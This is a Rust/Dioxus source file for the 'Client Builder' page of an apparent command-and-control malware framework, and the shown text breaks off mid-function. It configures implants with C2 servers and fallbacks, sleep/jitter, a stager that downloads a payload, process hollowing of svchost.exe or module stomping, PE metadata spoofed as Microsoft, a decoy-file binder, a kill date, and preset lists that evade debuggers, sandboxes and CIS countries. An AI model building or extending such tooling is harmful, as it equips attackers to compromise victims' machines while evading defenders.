use crate::auth_state::AuthState;
use dioxus::prelude::*;
use lucide_dioxus::{Download, ChevronDown, ChevronRight};
use shared::models::builder::BuildRecord;
use crate::views::PremiumStyles;

// Import our modular subcomponents
mod components;
mod utils;
mod validation;

use validation::*;

#[derive(Clone, Debug, serde::Serialize, serde::Deserialize, PartialEq)]
pub struct UiCondition {
    pub ctype: String,
    pub action: String,
    pub value: String,
}

#[component]
pub fn Builder() -> Element {
    let auth = use_context::<AuthState>();

    let mut build_status = use_signal(|| "Ready to build.".to_string());
    let mut is_building = use_signal(|| false);
    let mut build_log = use_signal(String::new);

    // Config
    let mut server_ip = use_signal(|| "127.0.0.1".to_string());
    let mut server_port = use_signal(|| "4433".to_string());
    let server_name = use_signal(|| "cumster.local".to_string());
    let mut sleep_interval = use_signal(|| "2".to_string());
    let jitter_pct = use_signal(|| "20".to_string());
    let mut build_target = use_signal(|| "windows-x64".to_string());

    let mut fallback_ip = use_signal(|| "".to_string());
    let mut fallback_port = use_signal(|| "".to_string());
    let mut fallback_collapsed = use_signal(|| true);

    let mut enable_kill_date = use_signal(|| false);
    let mut kill_date_str = use_signal(|| "".to_string());

    let mut enable_delay = use_signal(|| false);
    let mut delay_secs_str = use_signal(|| "".to_string());

    let mut enable_msgbox = use_signal(|| false);
    let mut msgbox_title_str = use_signal(|| "Error".to_string());
    let mut msgbox_message_str = use_signal(|| "".to_string());
    let mut msgbox_icon_str = use_signal(|| "error".to_string());

    // PE Metadata
    let mut pe_desc = use_signal(|| "Windows Service Host".to_string());
    let mut pe_product = use_signal(|| "Microsoft Windows".to_string());
    let mut pe_company = use_signal(|| "Microsoft Corporation".to_string());
    let mut pe_version = use_signal(|| "10.0.0.0".to_string());
    let mut pe_icon = use_signal(|| "".to_string());
    let mut pe_metadata_collapsed = use_signal(|| true);

    // Execution Conditions
    let mut conditions = use_signal(|| Vec::<UiCondition>::new());
    let mut conditions_collapsed = use_signal(|| true);

    // Stager Config
    let mut stager_url = use_signal(|| "http://127.0.0.1:8081/api/payload".to_string());
    let mut bound_file = use_signal(|| String::new());
    let mut payload_key = use_signal(|| {
        let u = uuid::Uuid::new_v4().simple().to_string();
        // Replace the last character with 'X' so it is guaranteed to NOT be valid hex.
        // This ensures stager's build.rs treats it as a 32-byte ASCII string rather than 16-byte hex.
        format!("{}X", &u[..31])
    });
    let mut stager_exec = use_signal(|| "dropper".to_string());
    let mut hollow_target = use_signal(|| "C:\\Windows\\System32\\svchost.exe".to_string());
    let stager_debug = use_signal(|| false);

    // Build history
    let mut builds = use_signal(Vec::<BuildRecord>::new);
    let mut last_build_filename = use_signal(|| None::<String>);

    // Load stager config from settings + build history
    use_future(move || async move {
        let api_url = AuthState::api_url();
        if let Some(client) = auth.api_client() {
            // Load settings
            if let Ok(resp) = client.get(format!("{}/api/settings", api_url)).send().await {
                if let Ok(map) = resp
                    .json::<std::collections::HashMap<String, String>>()
                    .await
                {
                    if let Some(v) = map.get("stager_url") {
                        stager_url.set(v.clone());
                    }
                    if let Some(v) = map.get("bound_file") {
                        bound_file.set(v.clone());
                    }
                    if let Some(v) = map.get("payload_key") {
                        payload_key.set(v.clone());
                    }
                }
            }
            // Load build history
            if let Ok(resp) = client.get(format!("{}/api/builds", api_url)).send().await {
                if let Ok(list) = resp.json::<Vec<BuildRecord>>().await {
                    builds.set(list);
                }
            }
        }
    });

    let mut start_build = move |build_stager_too: bool| {
        if *is_building.read() {
            return;
        }
        is_building.set(true);
        build_log.set(String::new());
        last_build_filename.set(None);
        build_status.set(if build_stager_too {
            "Preparing automated build on server...".into()
        } else {
            "Preparing build on server...".into()
        });

        let ip = server_ip().clone();
        let port_val = server_port().clone();
        let name = server_name().clone();
        let sleep = sleep_interval().clone();
        let jitter = jitter_pct().clone();
        let target = build_target().clone();
        let f_ip = fallback_ip().clone();
        let f_port = fallback_port().clone();
        let desc = pe_desc().clone();
        let product = pe_product().clone();
        let company = pe_company().clone();
        let version = pe_version().clone();
        let icon = pe_icon().clone();

        let kill_date_timestamp = if enable_kill_date() {
            if !kill_date_str().is_empty() {
                use chrono::TimeZone;
                chrono::NaiveDate::parse_from_str(&kill_date_str(), "%Y-%m-%d")
                    .ok()
                    .and_then(|d| d.and_hms_opt(0, 0, 0))
                    .map(|dt| chrono::Utc.from_utc_datetime(&dt).timestamp() as u64)
            } else {
                Some(0)
            }
        } else {
            None
        };

        let delay_execution_secs = if enable_delay() && !delay_secs_str().is_empty() {
            delay_secs_str().parse::<u64>().ok()
        } else {
            None
        };

        let m_title = if enable_msgbox() { Some(msgbox_title_str()) } else { None };
        let m_message = if enable_msgbox() { Some(msgbox_message_str()) } else { None };
        let m_icon = if enable_msgbox() { Some(msgbox_icon_str()) } else { None };

        let conds: Vec<serde_json::Value> = conditions.read().iter().map(|c| {
            serde_json::json!({
                "ctype": c.ctype,
                "action": c.action,
                "value": c.value
            })
        }).collect();
        let final_conds = if conds.is_empty() { None } else { Some(conds) };

        let s_url = stager_url().clone();
        let b_file = bound_file().clone();
        let s_key = if build_stager_too {
            let key = uuid::Uuid::new_v4().simple().to_string();
            payload_key.set(key.clone());
            key
        } else {
            payload_key().clone()
        };
        let s_exec = stager_exec().clone();
        let s_hollow_target = hollow_target().clone();
        let s_debug = stager_debug().clone();

        spawn(async move {
            let client = match auth.api_client() {
                Some(c) => c,
                None => {
                    build_status.set("✗ Error: Not authenticated".into());
                    is_building.set(false);
                    return;
                }
            };

            // If building stager, save stager settings first
            if build_stager_too {
                let mut map = std::collections::HashMap::new();
                map.insert("stager_url".to_string(), s_url.clone());
                map.insert("bound_file".to_string(), b_file.clone());
                map.insert("payload_key".to_string(), s_key.clone());
                let _ = client
                    .put(format!("{}/api/settings", AuthState::api_url()))
                    .json(&map)
                    .send()
                    .await;
                if s_key.len() != 32 {
                    build_status.set(format!(
                        "✗ Payload key must be exactly 32 characters (got {})",
                        s_key.len()
                    ));
                    is_building.set(false);
                    return;
                }
            }

            build_status.set("Triggering build on server backend...".into());

            let resp = client
                .post(format!("{}/api/builds/trigger", AuthState::api_url()))
                .json(&serde_json::json!({
                    "server_ip": ip,
                    "server_port": port_val,
                    "server_name": name,
                    "sleep_interval": sleep,
                    "jitter_pct": jitter,
                    "build_target": target,
                    "fallback_ip": f_ip,
                    "fallback_port": f_port,
                    "pe_desc": desc,
                    "pe_product": product,
                    "pe_company": company,
                    "pe_version": version,
                    "pe_icon": icon,
                    "build_stager_too": build_stager_too,
                    "stager_url": s_url,
                    "bound_file": if b_file.trim().is_empty() { serde_json::Value::Null } else { serde_json::Value::String(b_file.trim().to_string()) },
                    "payload_key": s_key,
                    "stager_exec": s_exec,
                    "hollow_target": s_hollow_target,
                    "stager_debug": s_debug,
                    "kill_date": kill_date_timestamp,
                    "delay_execution": delay_execution_secs,
                    "msgbox_title": m_title,
                    "msgbox_message": m_message,
                    "msgbox_icon": m_icon,
                    "conditions": final_conds,
                }))
                .send()
                .await;

            let build_id = match resp {
                Ok(r) => {
                    if r.status().is_success() {
                        if let Ok(json) = r.json::<serde_json::Value>().await {
                            json["build_id"].as_i64()
                        } else {
                            None
                        }
                    } else {
                        let err_text = r.text().await.unwrap_or_default();
                        build_status.set(format!("✗ Trigger build failed: {}", err_text));
                        None
                    }
                }
                Err(e) => {
                    build_status.set(format!("✗ API connection error: {}", e));
                    None
                }
            };

            let build_id = match build_id {
                Some(id) => id,
                None => {
                    is_building.set(false);
                    return;
                }
            };

            // Enter polling loop
            loop {
                crate::sleep(std::time::Duration::from_millis(1500)).await;

                let status_url = format!("{}/api/builds/status/{}", AuthState::api_url(), build_id);
                match client.get(&status_url).send().await {
                    Ok(r) => {
                        if let Ok(json) = r.json::<serde_json::Value>().await {
                            let status = json["status"].as_str().unwrap_or("failed").to_string();
                            let logs = json["build_log"].as_str().unwrap_or("").to_string();
                            let artifact_path = json["artifact_path"].as_str().map(|s| s.to_string());

                            build_log.set(logs);

                            if status == "success" {
                                if let Some(path) = artifact_path {
                                    build_status.set(format!("✓ Build complete — Payload: {}", path));
                                    last_build_filename.set(Some(path));
                                } else {
                                    build_status.set("✓ Build complete".into());
                                }
                                break;
                            } else if status == "failed" {
                                build_status.set("✗ Server build failed. Check logs below.".into());
                                break;
                            } else {
                                build_status.set(format!("Building payload (ID: {})...", build_id));
                            }
                        } else {
                            build_status.set("✗ Error parsing status response".into());
                            break;
                        }
                    }
                    Err(e) => {
                        build_status.set(format!("✗ Error polling build status: {}", e));
                        break;
                    }
                }
            }

            // Refresh build history
            if let Ok(resp) = client.get(format!("{}/api/builds", AuthState::api_url())).send().await {
                if let Ok(list) = resp.json::<Vec<BuildRecord>>().await {
                    builds.set(list);
                }
            }

            is_building.set(false);
        });
    };

    // Active validation states - read signals efficiently without cloning on every keystroke
    let ip_val = server_ip.read();
    let server_ip_err = validate_ip_or_domain(&ip_val);

    let port_val = server_port.read();
    let server_port_err = validate_port(&port_val);

    let name_val = server_name.read();
    let server_name_err = validate_sni(&name_val);

    let sleep_val = sleep_interval.read();
    let sleep_interval_err = validate_sleep(&sleep_val);

    let jitter_val = jitter_pct.read();
    let jitter_pct_err = validate_jitter(&jitter_val);

    let pe_version_val = pe_version.read();
    let pe_version_err = validate_pe_version(&pe_version_val);

    let icon_val = pe_icon.read();
    let pe_icon_err = validate_pe_icon(&icon_val);

    let stager_url_val = stager_url.read();
    let stager_url_err = validate_stager_url(&stager_url_val, true);

    let key_val = payload_key.read();
    let payload_key_err = validate_payload_key(&key_val, true);

    let hollow_val = hollow_target.read();
    let hollow_target_err = validate_hollow_target(&hollow_val, stager_exec.read().as_str() == "hollowing");

    let fallback_ip_val = fallback_ip.read();
    let fallback_ip_err = validate_optional_ip_or_domain(&fallback_ip_val);

    let fallback_port_val = fallback_port.read();
    let fallback_port_err = validate_optional_port(&fallback_port_val);

    let is_client_valid = server_ip_err.is_none()
        && server_port_err.is_none()
        && server_name_err.is_none()
        && sleep_interval_err.is_none()
        && jitter_pct_err.is_none()
        && pe_version_err.is_none()
        && pe_icon_err.is_none()
        && fallback_ip_err.is_none()
        && fallback_port_err.is_none();

    let _is_stager_valid = is_client_valid
        && stager_url_err.is_none()
        && payload_key_err.is_none()
        && hollow_target_err.is_none();

    rsx! {
        PremiumStyles {}
        
        div {
            class: "h-full flex flex-col",
            
            // Toolbar
            div {
                class: "flex items-center px-3 py-2 bg-[var(--surface-glass)] border-b border-[var(--border-subtle)] rounded-t-lg",
                lucide_dioxus::Wrench { size: 13, class: "text-[var(--accent)] mr-2" }
                span { class: "text-xs font-medium text-[var(--text-primary)]",
                    "Client Builder"
                }
            }
            
            div {
                class: "flex-1 flex overflow-hidden",
                
                // Left Column: Configurations
                div {
                    class: "w-80 p-4 overflow-auto border-r border-[var(--border-subtle)] flex flex-col gap-4",
                    
                    // Connection Section
                    div {
                        h3 { class: "text-[10px] font-semibold tracking-wider text-[var(--text-secondary)] uppercase mt-0 mb-2", "Connection" }
                        div { class: "flex flex-col gap-3",
                            div {
                                label { class: "text-[10px] font-medium text-[var(--text-secondary)] uppercase mb-1 block", "IP / DNS" }
                                input {
                                    r#type: "text",
                                    value: server_ip,
                                    disabled: is_building(),
                                    oninput: move |e| server_ip.set(e.value().clone()),
                                    class: "w-full px-2 py-1.5 rounded text-[11px] font-mono bg-transparent border border-[var(--border-subtle)] text-[var(--text-primary)] outline-none focus:border-[var(--accent)]",
                                }
                            }
                            div {
                                label { class: "text-[10px] font-medium text-[var(--text-secondary)] uppercase mb-1 block", "Port" }
                                input {
                                    r#type: "text",
                                    value: server_port,
                                    disabled: is_building(),
                                    oninput: move |e| server_port.set(e.value().clone()),
                                    class: "w-full px-2 py-1.5 rounded text-[11px] font-mono bg-transparent border border-[var(--border-subtle)] text-[var(--text-primary)] outline-none focus:border-[var(--accent)]",
                                }
                            }
                            // Fallback Connection Collapsible
                            div {
                                class: "flex items-center gap-1 cursor-pointer select-none py-1.5 hover:opacity-80 transition-opacity",
                                onclick: move |_| fallback_collapsed.set(!fallback_collapsed()),
                                if fallback_collapsed() {
                                    ChevronRight { size: 12, class: "text-[var(--text-secondary)]" }
                                } else {
                                    ChevronDown { size: 12, class: "text-[var(--text-secondary)]" }
                                }
                                span { class: "text-[10px] font-semibold uppercase tracking-wider text-[var(--text-secondary)]", "Fallback Connection" }
                            }

                            if !fallback_collapsed() {
                                div { class: "flex flex-col gap-3 p-2 rounded bg-[rgba(255,255,255,0.01)] border border-[var(--border-subtle)]",
                                    div {
                                        label { class: "text-[9px] text-[var(--text-secondary)] block mb-0.5", "Fallback IP / DNS (optional)" }
                                        input {
                                            r#type: "text",
                                            value: fallback_ip,
                                            placeholder: "backup.domain.local",
                                            disabled: is_building(),
                                            oninput: move |e| fallback_ip.set(e.value().clone()),
                                            class: format!("w-full px-1.5 py-1 rounded-sm text-[10px] bg-transparent border text-[var(--text-primary)] outline-none focus:border-[var(--accent)] {}",
                                                if fallback_ip_err.is_some() { "border-red-500/50" } else { "border-[var(--border-subtle)]" }
                                            ),
                                        }
                                        if let Some(err) = fallback_ip_err {
                                            span { class: "text-[8px] text-red-400 mt-0.5 block", "{err}" }
                                        }
                                    }
                                    div {
                                        label { class: "text-[9px] text-[var(--text-secondary)] block mb-0.5", "Fallback Port (optional)" }
                                        input {
                                            r#type: "text",
                                            value: fallback_port,
                                            placeholder: "443",
                                            disabled: is_building(),
                                            oninput: move |e| fallback_port.set(e.value().clone()),
                                            class: format!("w-full px-1.5 py-1 rounded-sm text-[10px] bg-transparent border text-[var(--text-primary)] outline-none focus:border-[var(--accent)] {}",
                                                if fallback_port_err.is_some() { "border-red-500/50" } else { "border-[var(--border-subtle)]" }
                                            ),
                                        }
                                        if let Some(err) = fallback_port_err {
                                            span { class: "text-[8px] text-red-400 mt-0.5 block", "{err}" }
                                        }
                                    }
                                }
                            }
                            div {
                                label { class: "text-[10px] font-medium text-[var(--text-secondary)] uppercase mb-1 block", "Sleep Interval (sec)" }
                                input {
                                    r#type: "text",
                                    value: sleep_interval,
                                    disabled: is_building(),
                                    oninput: move |e| sleep_interval.set(e.value().clone()),
                                    class: "w-full px-2 py-1.5 rounded text-[11px] font-mono bg-transparent border border-[var(--border-subtle)] text-[var(--text-primary)] outline-none focus:border-[var(--accent)]",
                                }
                            }
                            div {
                                label { class: "text-[10px] font-medium text-[var(--text-secondary)] uppercase mb-1 block", "Stager URL" }
                                input {
                                    r#type: "text",
                                    value: stager_url,
                                    disabled: is_building(),
                                    oninput: move |e| stager_url.set(e.value().clone()),
                                    class: format!("w-full px-2 py-1.5 rounded text-[11px] font-mono bg-transparent border text-[var(--text-primary)] outline-none focus:border-[var(--accent)] {}",
                                        if stager_url_err.is_some() { "border-red-500/50" } else { "border-[var(--border-subtle)]" }
                                    ),
                                }
                                if let Some(err) = stager_url_err {
                                    span { class: "text-[8px] text-red-400 mt-0.5 block", "{err}" }
                                }
                            }
                        }
                    }
                    
                    // Build Options
                    div {
                        h3 { class: "text-[10px] font-semibold tracking-wider text-[var(--text-secondary)] uppercase mt-0 mb-2", "Build Options" }
                        div { class: "flex flex-col gap-3",
                            div {
                                label { class: "text-[10px] font-medium text-[var(--text-secondary)] uppercase mb-1 block", "Target OS" }
                                div { class: "flex gap-1",
                                    for target in ["windows-x64", "windows-x86", "linux-x64", "macos-x64"] {
                                        {
                                            let is_active = build_target() == target;
                                            rsx! {
                                                button {
                                                    key: "{target}",
                                                    onclick: move |_| build_target.set(target.to_string()),
                                                    disabled: is_building(),
                                                    class: format!("flex-1 px-2 py-1 rounded text-[10px] font-medium capitalize transition-colors border outline-none cursor-pointer {}", 
                                                        if is_active { "bg-[var(--accent-dim)] text-[var(--accent)] border-[var(--accent)]" } else { "bg-transparent text-[var(--text-secondary)] border-[var(--border-subtle)]" }
                                                    ),
                                                    "{target.replace(\"-x64\", \" x64\").replace(\"-x86\", \" x86\")}"
                                                }
                                            }
                                        }
                                    }
                                }
                            }
                            
                            // Output name
                            div {
                                label { class: "text-[10px] font-medium text-[var(--text-secondary)] uppercase mb-1 block", "Output Filename" }
                                input {
                                    r#type: "text",
                                    value: pe_desc,
                                    disabled: is_building(),
                                    oninput: move |e| pe_desc.set(e.value().clone()),
                                    class: "w-full px-2 py-1.5 rounded text-[11px] font-mono bg-transparent border border-[var(--border-subtle)] text-[var(--text-primary)] outline-none focus:border-[var(--accent)]",
                                }
                            }
                            
                            // Spoof metadata checklist
                            label { class: "flex items-center gap-2 cursor-pointer select-none",
                                input {
                                    r#type: "checkbox",
                                    class: "custom-checkbox",
                                    checked: !pe_metadata_collapsed(),
                                    onchange: move |e| pe_metadata_collapsed.set(!e.checked()),
                                }
                                span { class: "text-[11px] font-medium text-[var(--text-primary)]", "Spoof file metadata" }
                            }
                            
                            if !pe_metadata_collapsed() {
                                div { class: "flex flex-col gap-1.5 p-2 rounded bg-[rgba(255,255,255,0.01)] border border-[var(--border-subtle)]",
                                    div {
                                        label { class: "text-[9px] text-[var(--text-secondary)] block mb-0.5", "Product Name" }
                                        input {
                                            r#type: "text",
                                            value: pe_product,
                                            disabled: is_building(),
                                            oninput: move |e| pe_product.set(e.value().clone()),
                                            class: "w-full px-1.5 py-1 rounded-sm text-[10px] bg-transparent border border-[var(--border-subtle)] text-[var(--text-primary)] outline-none focus:border-[var(--accent)]",
                                        }
                                    }
                                    div {
                                        label { class: "text-[9px] text-[var(--text-secondary)] block mb-0.5", "Company Name" }
                                        input {
                                            r#type: "text",
                                            value: pe_company,
                                            disabled: is_building(),
                                            oninput: move |e| pe_company.set(e.value().clone()),
                                            class: "w-full px-1.5 py-1 rounded-sm text-[10px] bg-transparent border border-[var(--border-subtle)] text-[var(--text-primary)] outline-none focus:border-[var(--accent)]",
                                        }
                                    }
                                    div {
                                        label { class: "text-[9px] text-[var(--text-secondary)] block mb-0.5", "File Version" }
                                        input {
                                            r#type: "text",
                                            value: pe_version,
                                            disabled: is_building(),
                                            oninput: move |e| pe_version.set(e.value().clone()),
                                            class: format!("w-full px-1.5 py-1 rounded-sm text-[10px] bg-transparent border text-[var(--text-primary)] outline-none focus:border-[var(--accent)] {}",
                                                if pe_version_err.is_some() { "border-red-500/50" } else { "border-[var(--border-subtle)]" }
                                            ),
                                        }
                                        if let Some(err) = pe_version_err {
                                            span { class: "text-[8px] text-red-400 mt-0.5 block", "{err}" }
                                        }
                                    }
                                    div {
                                        label { class: "text-[9px] text-[var(--text-secondary)] block mb-0.5", "Icon Path (.ico)" }
                                        input {
                                            r#type: "text",
                                            value: pe_icon,
                                            disabled: is_building(),
                                            placeholder: "e.g., C:\\assets\\app.ico",
                                            oninput: move |e| pe_icon.set(e.value().clone()),
                                            class: format!("w-full px-1.5 py-1 rounded-sm text-[10px] bg-transparent border text-[var(--text-primary)] outline-none focus:border-[var(--accent)] {}",
                                                if pe_icon_err.is_some() { "border-red-500/50" } else { "border-[var(--border-subtle)]" }
                                            ),
                                        }
                                        if let Some(err) = pe_icon_err {
                                            span { class: "text-[8px] text-red-400 mt-0.5 block", "{err}" }
                                        }
                                    }
                                }
                            }
                            
                            // File Binder
                            div {
                                label { class: "text-[10px] font-medium text-[var(--text-secondary)] uppercase mb-1 block", "File Binder (Optional)" }
                                input {
                                    r#type: "text",
                                    value: bound_file,
                                    disabled: is_building(),
                                    placeholder: "e.g., C:\\assets\\decoy.pdf",
                                    oninput: move |e| bound_file.set(e.value().clone()),
                                    class: "w-full px-2 py-1.5 rounded text-[11px] font-mono bg-transparent border border-[var(--border-subtle)] text-[var(--text-primary)] outline-none focus:border-[var(--accent)]",
                                }
                            }
                            
                            // Execution Method
                            div {
                                label { class: "text-[10px] font-medium text-[var(--text-secondary)] uppercase mb-1 block", "Execution Method" }
                                select {
                                    value: stager_exec,
                                    disabled: is_building(),
                                    onchange: move |e| stager_exec.set(e.value().clone()),
                                    class: "w-full px-2 py-1.5 rounded text-[11px] bg-[var(--bg-card)] border border-[var(--border-subtle)] text-[var(--text-primary)] outline-none focus:border-[var(--accent)]",
                                    option { value: "dropper", "Disk Dropper" }
                                    option { value: "hollowing", "Process Hollowing" }
                                    option { value: "stomping", "Module Stomping" }
                                }
                            }

                            // Self-destruct checklist
                            label { class: "flex items-center gap-2 cursor-pointer select-none",
                                input {
                                    r#type: "checkbox",
                                    class: "custom-checkbox",
                                    checked: enable_kill_date(),
                                    onchange: move |e| enable_kill_date.set(e.checked()),
                                }
                                span { class: "text-[11px] font-medium text-[var(--text-primary)]", "Enable self-destruct" }
                            }
                            
                            if enable_kill_date() {
                                div { class: "flex flex-col gap-1.5 p-2 rounded bg-[rgba(255,255,255,0.01)] border border-[var(--border-subtle)]",
                                    div {
                                        label { class: "text-[9px] text-[var(--text-secondary)] block mb-0.5", "Kill Date (optional)" }
                                        input {
                                            r#type: "date",
                                            value: kill_date_str,
                                            disabled: is_building(),
                                            oninput: move |e| kill_date_str.set(e.value().clone()),
                                            class: "w-full px-1.5 py-1 rounded-sm text-[10px] bg-transparent border border-[var(--border-subtle)] text-[var(--text-primary)] outline-none focus:border-[var(--accent)]",
                                        }
                                    }
                                }
                            }

                            // Delayed Execution checklist
                            label { class: "flex items-center gap-2 cursor-pointer select-none",
                                input {
                                    r#type: "checkbox",
                                    class: "custom-checkbox",
                                    checked: enable_delay(),
                                    onchange: move |e| enable_delay.set(e.checked()),
                                }
                                span { class: "text-[11px] font-medium text-[var(--text-primary)]", "Delayed Execution" }
                            }
                            
                            if enable_delay() {
                                div { class: "flex flex-col gap-1.5 p-2 rounded bg-[rgba(255,255,255,0.01)] border border-[var(--border-subtle)]",
                                    div {
                                        label { class: "text-[9px] text-[var(--text-secondary)] block mb-0.5", "Delay (seconds)" }
                                        input {
                                            r#type: "number",
                                            min: "1",
                                            value: delay_secs_str,
                                            placeholder: "e.g., 30",
                                            disabled: is_building(),
                                            oninput: move |e| delay_secs_str.set(e.value().clone()),
                                            class: "w-full px-1.5 py-1 rounded-sm text-[10px] bg-transparent border border-[var(--border-subtle)] text-[var(--text-primary)] outline-none focus:border-[var(--accent)]",
                                        }
                                    }
                                }
                            }

                            // Error Message checklist
                            label { class: "flex items-center gap-2 cursor-pointer select-none",
                                input {
                                    r#type: "checkbox",
                                    class: "custom-checkbox",
                                    checked: enable_msgbox(),
                                    onchange: move |e| enable_msgbox.set(e.checked()),
                                }
                                span { class: "text-[11px] font-medium text-[var(--text-primary)]", "Error Message" }
                            }
                            
                            if enable_msgbox() {
                                div { class: "flex flex-col gap-1.5 p-2 rounded bg-[rgba(255,255,255,0.01)] border border-[var(--border-subtle)]",
                                    div {
                                        label { class: "text-[9px] text-[var(--text-secondary)] block mb-0.5", "Title" }
                                        input {
                                            r#type: "text",
                                            value: msgbox_title_str,
                                            placeholder: "Error",
                                            disabled: is_building(),
                                            oninput: move |e| msgbox_title_str.set(e.value().clone()),
                                            class: "w-full px-1.5 py-1 rounded-sm text-[10px] bg-transparent border border-[var(--border-subtle)] text-[var(--text-primary)] outline-none focus:border-[var(--accent)]",
                                        }
                                    }
                                    div {
                                        label { class: "text-[9px] text-[var(--text-secondary)] block mb-0.5", "Message" }
                                        input {
                                            r#type: "text",
                                            value: msgbox_message_str,
                                            placeholder: "The application failed to initialize.",
                                            disabled: is_building(),
                                            oninput: move |e| msgbox_message_str.set(e.value().clone()),
                                            class: "w-full px-1.5 py-1 rounded-sm text-[10px] bg-transparent border border-[var(--border-subtle)] text-[var(--text-primary)] outline-none focus:border-[var(--accent)]",
                                        }
                                    }
                                    div {
                                        label { class: "text-[9px] text-[var(--text-secondary)] block mb-0.5", "Icon" }
                                        select {
                                            value: msgbox_icon_str,
                                            disabled: is_building(),
                                            onchange: move |e| msgbox_icon_str.set(e.value().clone()),
                                            class: "w-full px-1.5 py-1 rounded-sm text-[10px] bg-[var(--bg-card)] border border-[var(--border-subtle)] text-[var(--text-primary)] outline-none focus:border-[var(--accent)]",
                                            option { value: "error", "Error" }
                                            option { value: "warning", "Warning" }
                                            option { value: "info", "Information" }
                                        }
                                    }
                                }
                            }
                            
                            // Execution Conditions checklist
                            div {
                                class: "flex items-center gap-1 cursor-pointer select-none py-1.5 hover:opacity-80 transition-opacity",
                                onclick: move |_| conditions_collapsed.set(!conditions_collapsed()),
                                if conditions_collapsed() {
                                    ChevronRight { size: 12, class: "text-[var(--text-secondary)]" }
                                } else {
                                    ChevronDown { size: 12, class: "text-[var(--text-secondary)]" }
                                }
                                span { class: "text-[10px] font-semibold uppercase tracking-wider text-[var(--text-secondary)]", "Execution Conditions" }
                            }

                            if !conditions_collapsed() {
                                div { class: "flex flex-col gap-2 p-2 rounded bg-[rgba(255,255,255,0.01)] border border-[var(--border-subtle)]",
                                    
                                    // Presets Row
                                    div { class: "flex gap-1 flex-wrap mb-1",
                                        button {
                                            class: "px-1.5 py-0.5 rounded-sm text-[8px] font-medium bg-[var(--surface-hover)] text-[var(--text-secondary)] hover:text-[var(--text-primary)] border border-[var(--border-subtle)] cursor-pointer outline-none transition-colors",
                                            disabled: is_building(),
                                            onclick: move |_| {
                                                conditions.write().push(UiCondition {
                                                    ctype: "ProcessName".into(),
                                                    action: "Blacklist".into(),
                                                    value: "wireshark.exe, procmon.exe, x64dbg.exe, procexp.exe, processhacker.exe, fiddler.exe, dumpcap.exe, tcpview.exe, autoruns.exe".into(),
                                                });
                                            },
                                            "Load Anti-Analysis"
                                        }
                                        button {
                                            class: "px-1.5 py-0.5 rounded-sm text-[8px] font-medium bg-[var(--surface-hover)] text-[var(--text-secondary)] hover:text-[var(--text-primary)] border border-[var(--border-subtle)] cursor-pointer outline-none transition-colors",
                                            disabled: is_building(),
                                            onclick: move |_| {
                                                conditions.write().push(UiCondition {
                                                    ctype: "Username".into(),
                                                    action: "Blacklist".into(),
                                                    value: "sandbox, virus, malware, test, WDAGUtilityAccount, vmware, vbox, user".into(),
                                                });
                                            },
                                            "Load Sandboxes"
                                        }
                                        button {
                                            class: "px-1.5 py-0.5 rounded-sm text-[8px] font-medium bg-[var(--surface-hover)] text-[var(--text-secondary)] hover:text-[var(--text-primary)] border border-[var(--border-subtle)] cursor-pointer outline-none transition-colors",
                                            disabled: is_building(),
                                            onclick: move |_| {
                                                conditions.write().push(UiCondition {
                                                    ctype: "Country".into(),
                                                    action: "Blacklist".into(),
                                                    value: "RU, BY, KZ, AM, KG, AZ, TJ, UZ, MD".into(),
                                                });
                                            },
                                            "Load CIS Countries"
                                        }
                                    }

                                    for (i, cond) in conditions.read().iter().enumerate() {
                                        div { class: "flex gap-1 items-start", key: "{i}",
                                            div { class: "flex flex-col gap-1 w-1/3",
                                                select {
                                                    value: cond.ctype.clone(),
                                                    disabled: is_building(),
                                                    onchange: move |e| {
                                                        let mut list = conditions.write();
                                                        list[i].ctype = e.value().clone();
                                                    },
                                                    class: "w-full px-1.5 py-1 rounded-sm text-[9px] bg-[var(--bg-card)] border border-[var(--border-subtle)] text-[var(--text-primary)] outline-none focus:border-[var(--accent)]",
                                                    option { value: "Hostname", "Hostname" }
                                                    option { value: "Username", "Username" }
                                                    option { value: "Domain", "Domain" }
                                                    option { value: "ProcessName", "Process Name" }
                                                    option { value: "FilePath", "File Path" }
                                                    option { value: "Country", "Country" }
                                                }
                                                select {
                                                    value: cond.action.clone(),
                                                    disabled: is_building(),
                                                    onchange: move |e| {
                                                        let mut list = conditions.write();
                                                        list[i].action = e.value().clone();
                                                    },
                                                    class: "w-full px-1.5 py-1 rounded-sm text-[9px] bg-[var(--bg-card)] border border-[var(--border-subtle)] text-[var(--text-primary)] outline-none focus:border-[var(--accent)]",
                                                    option { value: "Whitelist", "Whitelist" }
                                                    option { value: "Blacklist", "Blacklist" }
                                                }
                                            }
                                            div { class: "flex-1 flex flex-col gap-1",
                                                input {
                                                    r#type: "text",
                                                    value: cond.value.clone(),
                                                    placeholder: "e.g., val1, val2",
                                                    disabled: is_building(),
                                                    oninput: move |e| {
                                                        let mut list = conditions.write();
                                                        list[i].value = e.value().clone();
                                                    },
                                                    class: "w-full px-1.5 py-1 rounded-sm text-[10px] bg-transparent border border-[var(--border-subtle)] text-[var(--text-primary)] outline-none focus:border-[var(--accent)] h-[44px]",
                                                }
                                            }
                                            button {
                                                class: "p-1 rounded bg-red-500/10 text-red-400 hover:bg-red-500/20 cursor-pointer border-none outline-none mt-[4px]",
                                                onclick: move |_| {
                                                    conditions.write().remove(i);
                                                },
                                                lucide_dioxus::Trash2 { size: 12 }
                                            }
                                        }
                                    }
                                    
                                    button {
                                        class: "mt-1 w-full py-1 rounded-sm text-[9px] font-medium bg-[var(--surface-hover)] text-[var(--text-secondary)] hover:text-[var(--text-primary)] border border-dashed border-[var(--border-subtle)] cursor-pointer outline-none transition-colors",
                                        onclick: move |_| {
                                            conditions.write().push(UiCondition {
                                                ctype: "Hostname".into(),
                                                action: "Whitelist".into(),
                                                value: "".into(),
                                            });
                                        },
                                        disabled: is_building(),
                                        "+ Add Condition"
                                    }
                                }
                            }

                        }
                    }
                    
                    // Buttons
                    div { class: "flex flex-col gap-2 mt-auto pt-4 border-t border-[var(--border-subtle)]",
                        button {
                            onclick: move |_| start_build(true),
                            disabled: is_building() || !is_client_valid,
                            class: format!("w-full flex items-center justify-center gap-2 py-2 rounded text-xs font-medium transition-all outline-none border-none cursor-pointer {}",
                                if is_building() { "bg-[var(--surface-hover)] text-[var(--text-secondary)] opacity-70" } else { "bg-[var(--accent)] text-black" }
                            ),
                            lucide_dioxus::Hammer { size: 14, class: if is_building() { "animate-pulse" } else { "" } }
                            if is_building() { "Building..." } else { "Compile" }
                        }
                        
                        if let Some(filename) = last_build_filename() {
                            button {
                                onclick: move |_| {
                                    let filename_clone = filename.clone();
                                    spawn(async move {
                                        let url = format!(
                                            "{}/api/builds/download/{}",
                                            AuthState::api_url(),
                                            filename_clone,
